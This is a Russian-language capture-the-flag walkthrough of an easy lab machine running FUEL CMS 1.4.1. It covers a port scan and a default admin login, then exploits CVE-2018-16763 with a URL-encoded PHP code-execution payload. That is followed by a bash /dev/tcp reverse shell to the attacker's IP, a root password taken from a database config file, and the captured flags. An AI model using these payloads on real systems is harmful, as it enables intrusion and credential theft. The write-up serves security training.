Сложность - лёгкая.

Найти: User.txt, Root.txt

Решение:
1.Сканируем порты машины:
```bash
  └─$ nmap -sS -sC -sV -p- -v 10.114.160.186        
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-17 12:41 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 12:41
  Completed NSE at 12:41, 0.00s elapsed
  Initiating NSE at 12:41
  Completed NSE at 12:41, 0.00s elapsed
  Initiating NSE at 12:41
  Completed NSE at 12:41, 0.00s elapsed
  Initiating Ping Scan at 12:41
  Scanning 10.114.160.186 [4 ports]
  Completed Ping Scan at 12:41, 0.07s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 12:41
  Completed Parallel DNS resolution of 1 host. at 12:41, 1.00s elapsed
  Initiating SYN Stealth Scan at 12:41
  Scanning 10.114.160.186 [65535 ports]
  Discovered open port 80/tcp on 10.114.160.186
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.114.160.186, 16) => Operation not permitted
  Offending packet: TCP 192.168.135.177:45709 > 10.114.160.186:53 S ttl=52 id=34136 iplen=44  seq=1649550831 win=1024 <mss 1460>
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.114.160.186, 16) => Operation not permitted
  Offending packet: TCP 192.168.135.177:45711 > 10.114.160.186:53 S ttl=46 id=47255 iplen=44  seq=1649419757 win=1024 <mss 1460>
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.114.160.186, 16) => Operation not permitted
  Offending packet: TCP 192.168.135.177:45713 > 10.114.160.186:53 S ttl=54 id=58313 iplen=44  seq=1649812971 win=1024 <mss 1460>
  Completed SYN Stealth Scan at 12:41, 38.37s elapsed (65535 total ports)
  Initiating Service scan at 12:41
  Scanning 1 service on 10.114.160.186
  Completed Service scan at 12:41, 7.08s elapsed (1 service on 1 host)
  NSE: Script scanning 10.114.160.186.
  Initiating NSE at 12:41
  Completed NSE at 12:42, 9.20s elapsed
  Initiating NSE at 12:42
  Completed NSE at 12:42, 2.01s elapsed
  Initiating NSE at 12:42
  Completed NSE at 12:42, 0.00s elapsed
  Nmap scan report for 10.114.160.186
  Host is up (0.051s latency).
  Not shown: 65533 closed tcp ports (reset)
  PORT   STATE    SERVICE VERSION
  53/tcp filtered domain
  80/tcp open     http    Apache httpd 2.4.18 ((Ubuntu))
  | http-methods: 
  |_  Supported Methods: HEAD
  |_http-title: Welcome to FUEL CMS
  | http-robots.txt: 1 disallowed entry 
  |_/fuel/
  
  NSE: Script Post-scanning.
  Initiating NSE at 12:42
  Completed NSE at 12:42, 0.00s elapsed
  Initiating NSE at 12:42
  Completed NSE at 12:42, 0.00s elapsed
  Initiating NSE at 12:42
  Completed NSE at 12:42, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 58.28 seconds
             Raw packets sent: 65597 (2.886MB) | Rcvd: 65576 (2.623MB)
```
На главной http странице видим:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/5c86fcc9-24af-4679-b498-0de3e2563b94" />
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/99151449-97f7-440e-9939-46236a1f55a2" />

Даже без брутфорса директорий, понимаем, что важная директория это http://10.114.160.186/fuel/. Там переходим на вход по логину и паролю в систему. Из второго скриншота видим логин и пароль admin:admin.
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/294faf7b-001a-4c98-9a66-01ecd0df8f80" />
Мы зашли в систему под админом. В коде разработчика мы видим версию веб-системы - FUEL CMS 1.4.1, а для этой системы есть уязвимость - CVE-2018-16763 — pre-auth PHP code evaluation/RCE через параметры pages/select или preview.

Пробуем проверить саму эту уязвимость:
```bash
└─$ nuclei -u http://10.114.160.186 -t http/cves/2018/CVE-2018-16763.yaml

                     __     _
   ____  __  _______/ /__  (_)
  / __ \/ / / / ___/ / _ \/ /
 / / / / /_/ / /__/ /  __/ /
/_/ /_/\__,_/\___/_/\___/_/   v3.11.1

                projectdiscovery.io

[INF] nuclei-templates are not installed, installing...
[INF] Successfully installed nuclei-templates at /home/_ZH_/.local/nuclei-templates
[INF] Current nuclei version: v3.11.1 (latest)
[INF] Current nuclei-templates version: v10.4.9 (latest)
[INF] New templates added in latest release: 123
[INF] Templates loaded for current scan: 1
[INF] Executing 1 signed templates from projectdiscovery/nuclei-templates
[INF] Targets loaded for current scan: 1
[CVE-2018-16763] [http] [critical] http://10.114.160.186/fuel/pages/select/?filter=%27%2bpi(print(%24a%3d%27system%27))%2b%24a(%27cat%20/etc/passwd%27)%2b%27
[INF] Scan completed in 314.573922ms. 1 matches found.
[INF] HTTP connections: 1 total, 1 new, 0 reused (0.0%)
```

Из этого вывода понимаем, что наша цель уязвима. Проверим выполнение команды:
```bash
curl -s 'http://10.114.160.186/fuel/pages/select/?filter=%27%2Bpi(print(%24a%3D%27system%27))%2B%24a(%27id%27)%2B%27'
```
На странице разработчика видим:
```bash
...
</div>systemuid=33(www-data) gid=33(www-data) groups=33(www-data)
...
```

Раз наш шелл работает, можно попробовать настроить реверс-шелл и поймать шелл жертвы на нашей системе:
На нашей системе:
```bash
nc -lvnp 4444
```
На нашей же системе, но в другом терминале:
```bash
curl -G 'http://10.114.160.186/fuel/pages/select/' \
  --data-urlencode "filter='+pi(print(\$a='system'))+\$a('bash -c \"bash -i >& /dev/tcp/192.168.135.177/4444 0>&1\"')+'"
```
Получаем вывод:
```bash
└─$ nc -lvnp 4444                                                                                                        
listening on [any] 4444 ...
connect to [192.168.135.177] from (UNKNOWN) [10.114.160.186] 42028
bash: cannot set terminal process group (1046): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu:/var/www/html$
```

Обычно, лёгкие флаги находятся в директории /home:
```bash
www-data@ubuntu:/$ cd home
cd home
www-data@ubuntu:/home$ ls
ls
www-data
www-data@ubuntu:/home$ cd www
cd www-data/
www-data@ubuntu:/home/www-data$ ls
ls
flag.txt
www-data@ubuntu:/home/www-data$ cat flag
cat flag.txt 
6470e394cbf6dab6a91682cc8585059b
```
Первый флаг нашли. Очевидно что доступ к root под запретом, а при попытке просмотра команд которые пользователь может выполнять с sudo но без использования пароля, прописав ```sudo -l```, мы получаем ошибку:
```bash
www-data@ubuntu:/home/www-data$ sudo -l
sudo -l
sudo: no tty present and no askpass program specified
```
У нас нету tty. Посмотрим, есть ли у нас python3 и получится ли исправить это дело с помощью специального скрипта:
```bash
www-data@ubuntu:/home/www-data$ which python3
which python3
/usr/bin/python3
www-data@ubuntu:/$ python3 -c 'import pty; pty.spawn("/bin/bash")'
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
сработало! Но всё равно нужен пароль для подключения к root. Вспомним, что мы изначально были в точке системы с директориями:
```bash
www-data@ubuntu:/var/www/html$ ls
ls
README.md
assets
composer.json
contributing.md
fuel
index.php
robots.txt
```
Здесь, смотря на определённый файл - ```/var/www/html/fuel/application/config/database.php```, мы наблюдаем наш пароль от root:
```bash
cat /var/www/html/fuel/application/config/database.php
...
$db['default'] = array(
        'dsn'   => '',
        'hostname' => 'localhost',
        'username' => 'root',
        'password' => 'mememe',
...
```
Пароль - ```mememe```. Входим под root и забираем наш флаг:
```bash
www-data@ubuntu:/$ su root
su root
Password: mememe

root@ubuntu:/# ls
ls
bin    dev   initrd.img      lib64       mnt   root  snap  tmp  vmlinuz
boot   etc   initrd.img.old  lost+found  opt   run   srv   usr
cdrom  home  lib             media       proc  sbin  sys   var
root@ubuntu:/# cd /root
cd /root
root@ubuntu:~# ls
ls
root.txt
root@ubuntu:~# cat root
cat root.txt 
b9bbcb33e11b80be759c4e844862482d
```
